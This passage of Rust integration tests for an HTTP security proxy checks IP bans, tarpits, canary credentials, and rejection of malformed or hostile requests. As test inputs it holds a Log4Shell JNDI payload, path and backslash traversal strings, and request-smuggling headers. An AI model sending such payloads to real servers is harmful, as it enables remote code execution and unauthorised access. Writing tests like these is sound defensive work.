    assert!(resp1.starts_with("HTTP/1.1 200 OK"), "got: {resp1}");
    assert_eq!(hits.load(Ordering::SeqCst), 1);

    // 2. Apply DropIp while the keep-alive socket stays open!
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: "198.51.100.88".parse().expect("ip"),
                ttl_secs: 600,
            },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );

    // 3. Request 2 on the SAME keep-alive socket -> 403 Forbidden + Connection: close + immediate EOF!
    ka.write_all(
        b"GET /api/ok HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.88\r\nConnection: keep-alive\r\n\r\n",
    )
    .await
    .expect("write req 2");
    let mut rest = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(2), ka.read_to_end(&mut rest))
        .await
        .expect("keep-alive socket must close promptly after 403 Connection: close")
        .expect("read to end");
    let resp2 = String::from_utf8_lossy(&rest);
    assert!(resp2.starts_with("HTTP/1.1 403 Forbidden"), "got: {resp2}");
    assert!(header_ci_contains(&resp2, "connection", "close"), "missing Connection: close: {resp2}");
    assert_eq!(hits.load(Ordering::SeqCst), 1, "banned keep-alive must not hit upstream");

    // 4. Verify serve_tarpit_immediate truncates body to tarpit_max_body_bytes = 256 (UTF-8 safe).
    let client = reqwest::Client::new();
    let verify_html = client
        .get(format!("http://{proxy_addr}{}?kind=muller_lyer", check_page().0))
        .header("X-Forwarded-For", "198.51.100.89")
        .send()
        .await
        .expect("get verify")
        .text()
        .await
        .expect("html");
    let challenge_id = check_token(&verify_html);
    let verify_resp = client
        .post(format!("http://{proxy_addr}{}", check_page().0))
        .header("X-Forwarded-For", "198.51.100.89")
        .json(&json!({ check_page().1[0]: challenge_id, check_page().1[1]: "equal" }))
        .send()
        .await
        .expect("post verify");
    assert_eq!(verify_resp.status(), StatusCode::OK);
    let body_bytes = verify_resp.bytes().await.expect("tarpit immediate bytes");
    assert!(
        !body_bytes.is_empty() && body_bytes.len() <= 256,
        "expected 1..=256 bytes, got {}",
        body_bytes.len()
    );
    assert!(std::str::from_utf8(&body_bytes).is_ok(), "truncated tarpit must remain valid UTF-8");

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_mcp_drop_all_five_routes_sse_bounds_and_multi_header_cookie_revoked_creds() {
    let mut policy = base_policy(
        DeploymentMode::Standalone,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("cidr")],
    );
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.tarpit_permits = 1;
    policy.http.tarpit_idle_timeout_secs = 1;

    let engine = fresh_engine();
    let revoked_bearer = engine.mint_stateless(
        CanaryKind::BearerToken,
        CanaryId([0x71; 8]),
        DEFAULT_HTTP_BEARER_SCOPE,
    );
    let revoked_api_key = engine.mint_stateless(
        CanaryKind::ApiKey,
        CanaryId([0x72; 8]),
        DEFAULT_HTTP_API_KEY_SCOPE,
    );

    let (deps, ban_table) = make_deps(Vec::new(), engine, None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let local_addr = server.local_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // 1. Pre-ban 198.51.100.91 with DropIp -> ALL 5 MCP routes return 403 + Connection: close.
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: "198.51.100.91".parse().expect("ip"),
                ttl_secs: 600,
            },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let client = reqwest::Client::new();
    let mcp_probes = [
        client
            .post(format!("http://{local_addr}/mcp"))
            .header("X-Forwarded-For", "198.51.100.91")
            .json(&json!({ "jsonrpc": "2.0", "id": 1, "method": "ping" })),
        client
            .get(format!("http://{local_addr}/mcp"))
            .header("X-Forwarded-For", "198.51.100.91"),
        client
            .delete(format!("http://{local_addr}/mcp"))
            .header("X-Forwarded-For", "198.51.100.91"),
        client
            .get(format!("http://{local_addr}/sse"))
            .header("X-Forwarded-For", "198.51.100.91"),
        client
            .post(format!("http://{local_addr}/messages?sessionId=sess-1"))
            .header("X-Forwarded-For", "198.51.100.91")
            .json(&json!({ "jsonrpc": "2.0", "id": 2, "method": "ping" })),
    ];
    for (idx, req) in mcp_probes.into_iter().enumerate() {
        let resp = req.send().await.expect("mcp dropped probe");
        assert_eq!(resp.status(), StatusCode::FORBIDDEN, "MCP route #{idx} must return 403");
        assert_eq!(
            resp.headers().get(CONNECTION).and_then(|v| v.to_str().ok()),
            Some("close"),
            "MCP route #{idx} must attach Connection: close"
        );
    }

    // 2. SSE permit cap (tarpit_permits = 1) + idle timeout (1s) releases permit automatically!
    let sse1 = client
        .get(format!("http://{local_addr}/sse"))
        .header("X-Forwarded-For", "203.0.113.10")
        .send()
        .await
        .expect("sse 1");
    assert_eq!(sse1.status(), StatusCode::OK);

    let sse2 = client
        .get(format!("http://{local_addr}/mcp"))
        .header("X-Forwarded-For", "203.0.113.11")
        .send()
        .await
        .expect("sse 2 saturated");
    assert_eq!(sse2.status(), StatusCode::TOO_MANY_REQUESTS);

    // Wait for sse1 to complete via idle timeout (1s), NOT by dropping client early!
    let sse1_body = tokio::time::timeout(Duration::from_secs(4), sse1.text())
        .await
        .expect("idle SSE stream must terminate via tarpit_idle_timeout_secs")
        .expect("sse1 body");
    assert!(sse1_body.contains("/messages?sessionId="));

    let sse3 = client
        .get(format!("http://{local_addr}/mcp"))
        .header("X-Forwarded-For", "203.0.113.12")
        .send()
        .await
        .expect("sse 3 after idle release");
    assert_eq!(sse3.status(), StatusCode::OK);
    drop(sse3);

    // 3. Revoked credentials hidden behind dummy Authorization + second X-Api-Key or Cookie -> 403!
    let bearer_hash: [u8; 32] = Sha256::digest(revoked_bearer.as_bytes()).into();
    let api_key_hash: [u8; 32] = Sha256::digest(revoked_api_key.as_bytes()).into();
    ban_table.apply_batch(
        &[
            EnforcementCommand::new(
                EnforcementAction::RevokeCredential {
                    canary_id: CanaryId([0x71; 8]),
                    token_hash: bearer_hash,
                },
                None,
                1,
                now_ms(),
                600,
            ),
            EnforcementCommand::new(
                EnforcementAction::RevokeCredential {
                    canary_id: CanaryId([0x72; 8]),
                    token_hash: api_key_hash,
                },
                None,
                1,
                now_ms(),
                600,
            ),
        ],
        now_ms(),
    );

    // Hidden in second Authorization header
    let hidden_auth = send_raw_http(
        check_addr,
        format!(
            "GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 203.0.113.20\r\nX-Original-URI: /api\r\nAuthorization: Bearer harmless\r\nAuthorization: Bearer {revoked_bearer}\r\nConnection: close\r\n\r\n"
        )
        .as_bytes(),
    )
    .await;
    assert!(hidden_auth.starts_with("HTTP/1.1 403 Forbidden"), "got: {hidden_auth}");

    // Hidden in X-Api-Key behind dummy Authorization
    let hidden_apikey = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "203.0.113.21")
        .header("X-Original-URI", "/api")
        .header("Authorization", "Bearer harmless")
        .header("X-Api-Key", &revoked_api_key)
        .send()
        .await
        .expect("hidden x-api-key");
    assert_eq!(hidden_apikey.status(), StatusCode::FORBIDDEN);

    // Hidden inside Cookie (quoted) behind dummy Authorization on both /_haldir/check and POST /mcp!
    let hidden_cookie_check = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "203.0.113.22")
        .header("X-Original-URI", "/api")
        .header("Authorization", "Bearer harmless")
        .header("Cookie", format!("theme=dark; api_token=\"{revoked_api_key}\""))
        .send()
        .await
        .expect("hidden cookie check");
    assert_eq!(hidden_cookie_check.status(), StatusCode::FORBIDDEN);

    let hidden_cookie_mcp = client
        .post(format!("http://{local_addr}/mcp"))
        .header("X-Forwarded-For", "203.0.113.23")
        .header("Authorization", "Bearer harmless")
        .header("Cookie", format!("sid=1; auth={revoked_bearer}"))
        .json(&json!({ "jsonrpc": "2.0", "id": 1, "method": "ping" }))
        .send()
        .await
        .expect("hidden cookie mcp");
    assert_eq!(hidden_cookie_mcp.status(), StatusCode::FORBIDDEN);

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_malformed_uri_null_and_raw_canary_plus_exploit_header_flood_unblinding() {
    let (upstream_addr, hits, up_tx) = spawn_echo_upstream().await;
    let engine = fresh_engine();
    let route_canary = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xF2; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );

    let mut policy = base_policy(
        DeploymentMode::Inline,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("cidr")],
    );
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.exploit_traps = true;
    let (deps, _) = make_deps(Vec::new(), engine, None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let proxy_addr = server.local_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // 1. /%ZZ/%00 returns 400 on BOTH /_haldir/check and inline proxy (0 upstream hits).
    let check_null = send_raw_http(
        check_addr,
        b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.101\r\nX-Original-URI: /%ZZ/%00\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(check_null.starts_with("HTTP/1.1 400 Bad Request"), "got: {check_null}");

    let inline_null = send_raw_http(
        proxy_addr,
        b"GET /%ZZ/%00 HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.101\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(inline_null.starts_with("HTTP/1.1 400 Bad Request"), "got: {inline_null}");

    // 2. /%ZZ/<route_canary> STILL triggers route canary via scan_raw_uri_segments on BOTH surfaces!
    let check_raw_canary = send_raw_http(
        check_addr,
        format!(
            "GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.102\r\nX-Original-URI: /%ZZ/{route_canary}\r\nConnection: close\r\n\r\n"
        )
        .as_bytes(),
    )
    .await;
    assert!(check_raw_canary.starts_with("HTTP/1.1 403 Forbidden"), "got: {check_raw_canary}");

    let inline_raw_canary = send_raw_http(
        proxy_addr,
        format!(
            "GET /%ZZ/{route_canary} HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.103\r\nConnection: close\r\n\r\n"
        )
        .as_bytes(),
    )
    .await;
    assert!(inline_raw_canary.starts_with("HTTP/1.1 403 Forbidden"), "got: {inline_raw_canary}");

    // 3. 25 benign User-Agent headers CANNOT blind a Log4Shell payload in Cookie!
    let mut ua_flood = String::new();
    for i in 0..25 {
        ua_flood.push_str(&format!("User-Agent: BenignBot/{i}.0\r\n"));
    }
    let check_flood = send_raw_http(
        check_addr,
        format!(
            "GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.104\r\nX-Original-URI: /api\r\n{ua_flood}Cookie: sess=${{jndi:ldap://192.0.2.1/unblind}}\r\nConnection: close\r\n\r\n"
        )
        .as_bytes(),
    )
    .await;
    assert!(check_flood.starts_with("HTTP/1.1 403 Forbidden"), "got: {check_flood}");
    assert!(header_ci_contains(&check_flood, "x-haldir-decision", "tarpit"));

    let inline_flood = send_raw_http(
        proxy_addr,
        format!(
            "GET /api HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.105\r\n{ua_flood}Cookie: sess=${{jndi:ldap://192.0.2.1/unblind}}\r\nConnection: close\r\n\r\n"
        )
        .as_bytes(),
    )
    .await;
    assert!(inline_flood.starts_with("HTTP/1.1 200 OK"), "expected exploit decoy: {inline_flood}");
    assert!(inline_flood.contains("AKIA"), "expected AKIA canary in decoy: {inline_flood}");
    assert_eq!(hits.load(Ordering::SeqCst), 0, "none of these probes may reach upstream");

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_inline_untrusted_headers_upstream_url_validation_and_base_path_escape() {
    // 1. parse_inline_upstream_url rejects query, fragment, and userinfo fail-closed at bind.
    for bad_url in [
        "http://127.0.0.1:8080/public?token=1",
        "http://127.0.0.1:8080/public#frag",
        "http://user:pass@127.0.0.1:8080/public",
    ] {
        let mut bad_policy = base_policy(DeploymentMode::Inline, Vec::new(), Vec::new());
        bad_policy.http.upstream_url = Some(bad_url.to_owned());
        let (deps, _) = make_deps(Vec::new(), fresh_engine(), None);
        let err = match HaldirHttpServer::bind(HttpServerConfig::new(bad_policy), deps) {
            Ok(_) => panic!("expected InvalidConfig for upstream_url={bad_url}"),
            Err(e) => e,
        };
        assert!(matches!(err, HttpError::InvalidConfig(_)), "got {err:?}");
    }

    // 2. Inline proxy with non-empty base path `/public` and NO trusted proxies.
    let (upstream_addr, hits, up_tx) = spawn_echo_upstream().await;
    let mut policy = base_policy(DeploymentMode::Inline, Vec::new(), Vec::new());
    policy.http.upstream_url = Some(format!("http://{upstream_addr}/public"));
    let (deps, _) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let proxy_addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // Untrusted forwarding headers are stripped/overwritten before upstream.
    let clean = send_raw_http(
        proxy_addr,
        b"GET /items HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Real-IP: 10.0.0.1\r\nForwarded: for=10.0.0.1\r\nX-Forwarded-Host: evil.com\r\nX-Forwarded-Proto: https\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(clean.starts_with("HTTP/1.1 200 OK"), "got: {clean}");
    let json = parse_raw_http_json_body(&clean);
    assert_eq!(json["path"].as_str(), Some("/public/items"));
    let hdrs = json["headers"].as_object().expect("headers");
    assert_eq!(hdrs.get("x-forwarded-for").and_then(Value::as_str), Some("127.0.0.1"));
    assert_eq!(hdrs.get("x-real-ip").and_then(Value::as_str), Some("127.0.0.1"));
    assert!(!hdrs.contains_key("forwarded"), "Forwarded leaked: {hdrs:?}");
    assert_eq!(hdrs.get("x-forwarded-host").and_then(Value::as_str), Some("127.0.0.1"), "X-Forwarded-Host leaked");
    assert!(!hdrs.contains_key("x-forwarded-proto"), "X-Forwarded-Proto leaked: {hdrs:?}");
    assert_eq!(hits.load(Ordering::SeqCst), 1);

    // Base-path escape attempts (`/../admin`, `/%2e%2e/admin`, `/../public_secret`, `OPTIONS *`) -> 400!
    for req in [
        "GET /../admin HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
        "GET /%2e%2e/admin HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
        "GET /../public_secret HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
        "OPTIONS * HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
    ] {
        let resp = send_raw_http(proxy_addr, req.as_bytes()).await;
        assert!(
            resp.starts_with("HTTP/1.1 400 Bad Request"),
            "expected 400 for base-path escape `{req}`, got: {resp}"
        );
    }
    assert_eq!(hits.load(Ordering::SeqCst), 1, "base-path escapes must never reach upstream");

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    task.await.expect("join").expect("serve");
}

fn compute_v2_hmac_header(
    secret: &[u8],
    ts_str: &str,
    method: &str,
    path: &str,
    body: &[u8],
) -> String {
    let mut payload = Vec::new();
    payload.extend_from_slice(b"v2\n");
    payload.extend_from_slice(ts_str.as_bytes());
    payload.push(b'\n');
    payload.extend_from_slice(method.as_bytes());
    payload.push(b'\n');
    payload.extend_from_slice(path.as_bytes());
    payload.push(b'\n');
    payload.extend_from_slice(body);
    compute_hmac_sha256_header(secret, &payload).expect("compute v2 hmac")
}

fn build_proxy_v2_ipv4_header(
    src: Ipv4Addr,
    dst: Ipv4Addr,
    src_port: u16,
    dst_port: u16,
) -> Vec<u8> {
    let mut buf = Vec::with_capacity(28);
    buf.extend_from_slice(b"\r\n\r\n\0\r\nQUIT\n");
    buf.push(0x21); // v2 + PROXY
    buf.push(0x11); // AF_INET + STREAM
    buf.extend_from_slice(&12u16.to_be_bytes());
    buf.extend_from_slice(&src.octets());
    buf.extend_from_slice(&dst.octets());
    buf.extend_from_slice(&src_port.to_be_bytes());
    buf.extend_from_slice(&dst_port.to_be_bytes());
    buf
}

#[tokio::test]
async fn test_wave_b_h2_empty_and_malformed_forwarding_headers_fail_closed() {
    let allowlist: Vec<IpNet> = vec!["127.0.0.1/8".parse().expect("allowlist")];
    let trusted: Vec<IpNet> = vec!["127.0.0.1/8".parse().expect("trusted")];
    let mut policy = base_policy(DeploymentMode::ForwardAuth, allowlist.clone(), trusted);
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    let (deps, _) = make_deps(allowlist, fresh_engine(), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // Empty/malformed client-IP headers from a trusted proxy MUST return 400 (no 127.0.0.1 allowlist bypass).
    let raw_cases: [(&str, &[u8]); 6] = [
        (
            "empty X-Forwarded-For",
            b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Original-URI: /admin\r\nX-Forwarded-For: \r\nConnection: close\r\n\r\n",
        ),
        (
            "invalid X-Forwarded-For: unknown",
            b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Original-URI: /admin\r\nX-Forwarded-For: unknown\r\nConnection: close\r\n\r\n",
        ),
        (
            "empty X-Haldir-Client-IP must not fall back to XFF",
            b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Original-URI: /admin\r\nX-Haldir-Client-IP: \r\nX-Forwarded-For: 127.0.0.1\r\nConnection: close\r\n\r\n",
        ),
        (
            "invalid X-Haldir-Client-IP must not fall back to X-Real-IP",
            b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Original-URI: /admin\r\nX-Haldir-Client-IP: not-an-ip\r\nX-Real-IP: 127.0.0.1\r\nConnection: close\r\n\r\n",
        ),
        (
            "empty X-Real-IP",
            b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Original-URI: /admin\r\nX-Real-IP: \r\nConnection: close\r\n\r\n",
        ),
        (
            "non-UTF-8 X-Forwarded-For must not fall back to X-Real-IP",
            b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Original-URI: /admin\r\nX-Forwarded-For: \xFF\xFE\r\nX-Real-IP: 127.0.0.1\r\nConnection: close\r\n\r\n",
        ),
    ];
    for (label, raw) in raw_cases {
        let resp = send_raw_http(check_addr, raw).await;
        assert!(
            resp.starts_with("HTTP/1.1 400 Bad Request"),
            "{label}: expected 400, got: {resp}"
        );
        assert!(
            resp.contains("missing or invalid client ip"),
            "{label}: unexpected body: {resp}"
        );
    }

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_wave_b_h3_bodyless_transfer_encoding_and_l2_backslash_base_path_escape() {
    let (upstream_addr, hits, up_tx) = spawn_echo_upstream().await;
    let mut policy = base_policy(DeploymentMode::Inline, Vec::new(), Vec::new());
    policy.http.upstream_url = Some(format!("http://{upstream_addr}/public"));
    let (deps, _) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let proxy_addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // H3: GET/HEAD carrying Transfer-Encoding (or CL+TE) rejected with 400, 0 upstream hits.
    for (label, raw) in [
        (
            "GET TE: chunked empty",
            "GET /items HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        ),
        (
            "GET TE: chunked non-empty",
            "GET /items HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n",
        ),
        (
            "HEAD TE: chunked",
            "HEAD /items HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        ),
        (
            "GET CL + TE",
            "GET /items HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        ),
    ] {
        let resp = send_raw_http(proxy_addr, raw.as_bytes()).await;
        assert!(
            resp.starts_with("HTTP/1.1 400 Bad Request"),
            "{label}: expected 400, got: {resp}"
        );
    }

    // L2: Backslash traversal (literal, %5c, %5C, %255c) against /public base path -> 400.
    for path in [
        "/%5c..%5cadmin",
        "/%5C..%5Cadmin",
        "/%255c..%255cadmin",
        "/\\..\\admin",
    ] {
        let req = format!("GET {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n");
        let resp = send_raw_http(proxy_addr, req.as_bytes()).await;
        assert!(
            resp.starts_with("HTTP/1.1 400 Bad Request"),
            "expected 400 for backslash escape `{path}`, got: {resp}"
        );
        assert!(header_ci_contains(&resp, "connection", "close"));
    }
    assert_eq!(hits.load(Ordering::SeqCst), 0, "blocked probes must not hit upstream");

    // Control: normal GET /items still succeeds.
    let ok = send_raw_http(
        proxy_addr,
        b"GET /items HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(ok.starts_with("HTTP/1.1 200 OK"), "got: {ok}");
    assert_eq!(hits.load(Ordering::SeqCst), 1);

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_wave_b_h4_proxy_v2_per_ip_cap_and_early_drop() {
    let mut policy = base_policy(
        DeploymentMode::Standalone,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("trusted")],
    );
    policy.http.proxy_protocol_v2 = true;
    policy.http.max_connections_per_ip = 2;
    let mut cfg = HttpServerConfig::new(policy);
    cfg.header_read_timeout = Duration::from_secs(10);
    cfg.tarpit_chunk_delay = Duration::ZERO;
    cfg.tarpit_max_chunks = 4;

    let (deps, ban_table) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind");
    let addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    let ip_a = Ipv4Addr::new(198, 51, 100, 50);
    let ip_b = Ipv4Addr::new(198, 51, 100, 51);
    let pv2_a = build_proxy_v2_ipv4_header(ip_a, Ipv4Addr::LOCALHOST, 40000, addr.port());
    let pv2_b = build_proxy_v2_ipv4_header(ip_b, Ipv4Addr::LOCALHOST, 40001, addr.port());

    // 1. Hold 2 open PROXY v2 connections for ip_a.
    let mut held = Vec::new();
    for _ in 0..2 {
        let mut s = TcpStream::connect(addr).await.expect("connect held");
        s.write_all(&pv2_a).await.expect("write pv2");
        s.write_all(b"GET / HTTP/1.1\r\n").await.expect("partial http");
        held.push(s);
    }
    tokio::time::sleep(Duration::from_millis(60)).await;

    // 2. 3rd PROXY v2 connection for ip_a MUST be shed immediately before HTTP!
    let mut shed = TcpStream::connect(addr).await.expect("connect shed");
    shed.write_all(&pv2_a).await.expect("write pv2 shed");
    let _ = shed
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await;
    let mut buf = [0u8; 64];
    let shed_res = tokio::time::timeout(Duration::from_secs(2), shed.read(&mut buf))
        .await
        .expect("shed read timeout");
    assert!(
        matches!(shed_res, Ok(0) | Err(_)),
        "3rd PROXY v2 socket from same IP should be shed: {shed_res:?}"
    );

    // 3. Different PROXY v2 client ip_b is NOT starved and gets 200 OK.
    let mut other = TcpStream::connect(addr).await.expect("connect ip_b");
    other.write_all(&pv2_b).await.expect("write pv2_b");
    other
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await
        .expect("write http ip_b");
    let mut other_resp = String::new();
    tokio::time::timeout(Duration::from_secs(2), other.read_to_string(&mut other_resp))
        .await
        .expect("ip_b timeout")
        .expect("ip_b read");
    assert!(other_resp.starts_with("HTTP/1.1 200 OK"), "got: {other_resp}");

    // 4. Release held sockets -> ip_a recovers cleanly.
    drop(held);
    tokio::time::sleep(Duration::from_millis(60)).await;
    let mut rec = TcpStream::connect(addr).await.expect("connect recovered");
    rec.write_all(&pv2_a).await.expect("write pv2 rec");
    rec.write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await
        .expect("write http rec");
    let mut rec_resp = String::new();
    tokio::time::timeout(Duration::from_secs(2), rec.read_to_string(&mut rec_resp))
        .await
        .expect("rec timeout")
        .expect("rec read");
    assert!(rec_resp.starts_with("HTTP/1.1 200 OK"), "got: {rec_resp}");

    // 5. DropIp on ip_a drops PROXY v2 connection before HTTP/TLS!
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp { ip: IpAddr::V4(ip_a), ttl_secs: 600 },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let mut dropped = TcpStream::connect(addr).await.expect("connect dropped");
    dropped.write_all(&pv2_a).await.expect("write pv2 dropped");
    let _ = dropped
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await;
    let drop_res = tokio::time::timeout(Duration::from_secs(2), dropped.read(&mut buf))
        .await
        .expect("dropped pv2 timeout");
    assert!(
        matches!(drop_res, Ok(0) | Err(_)),
        "DropIp PROXY v2 socket must close before HTTP: {drop_res:?}"
    );

    // 6. TarpitIp on ip_a remains reachable (InvTarpitReachable).
    ban_table.unban_ip(IpAddr::V4(ip_a));
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::TarpitIp { actor: ActorKey::Ip(IpAddr::V4(ip_a)), ttl_secs: 600 },
            None,
            2,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let mut tarpitted = TcpStream::connect(addr).await.expect("connect tarpit");
    tarpitted.write_all(&pv2_a).await.expect("write pv2 tarpit");
    tarpitted
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await
        .expect("write http tarpit");
    let mut tarpit_resp = String::new();
    tokio::time::timeout(Duration::from_secs(2), tarpitted.read_to_string(&mut tarpit_resp))
        .await
        .expect("tarpit timeout")
        .expect("tarpit read");
    assert!(tarpit_resp.starts_with("HTTP/1.1 200 OK"), "tarpit must stay reachable: {tarpit_resp}");

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_wave_b_m1_timestamp_bound_hmac_non_loopback_read_m3_unban_and_l4_missing_host() {
    let policy = base_policy(
        DeploymentMode::ForwardAuth,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("trusted")],
    );
    let engine = fresh_engine();
    let route_canary = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xB4; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let (deps, _) = make_deps(Vec::new(), engine, Some(INGEST_SECRET.to_vec()));
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let admin_addr = server.admin_addr();
    let control_router = server.control_admin_router();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));
    let client = reqwest::Client::new();

    // L4: HTTP/1.1 request to /metrics missing Host header -> 421 Misdirected Request.
    let no_host = send_raw_http(
        admin_addr,
        b"GET /metrics HTTP/1.1\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(
        no_host.starts_with("HTTP/1.1 421 Misdirected Request"),
        "expected 421 on missing Host, got: {no_host}"
    );
    assert!(no_host.contains("missing admin host header"), "got: {no_host}");

    // M1 POST endpoints: static body MAC + X-Haldir-Timestamp rejected (401); valid v2 succeeds;
    // timestamp swap and cross-endpoint replay rejected (401); legacy body-only without ts succeeds.
    let ts_u64 = now_ms() / 1_000;
    let ts_str = ts_u64.to_string();
    let ts_tampered = (ts_u64 + 1).to_string();

    let waf_body = serde_json::to_vec(&json!({
        "source": "coraza",
        "rule_id": "942100",
        "category": "sqli",
        "client_ip": "198.51.100.64",
        "action": "tarpit"
    }))
    .expect("waf json");
    let waf_static_sig = compute_hmac_sha256_header(INGEST_SECRET, &waf_body).expect("hmac");
    let waf_v2_sig = compute_v2_hmac_header(
        INGEST_SECRET,
        &ts_str,
        "POST",
        "/_haldir/ingest/waf-alert",
        &waf_body,
    );

    // Static body MAC paired with X-Haldir-Timestamp -> 401!
    let tampered_static = client
        .post(format!("http://{admin_addr}/_haldir/ingest/waf-alert"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &waf_static_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(waf_body.clone())
        .send()
        .await
        .expect("static + ts");
    assert_eq!(tampered_static.status(), StatusCode::UNAUTHORIZED);

    // Valid v2 MAC paired with swapped timestamp -> 401!
    let swapped_ts = client
        .post(format!("http://{admin_addr}/_haldir/ingest/waf-alert"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &waf_v2_sig)
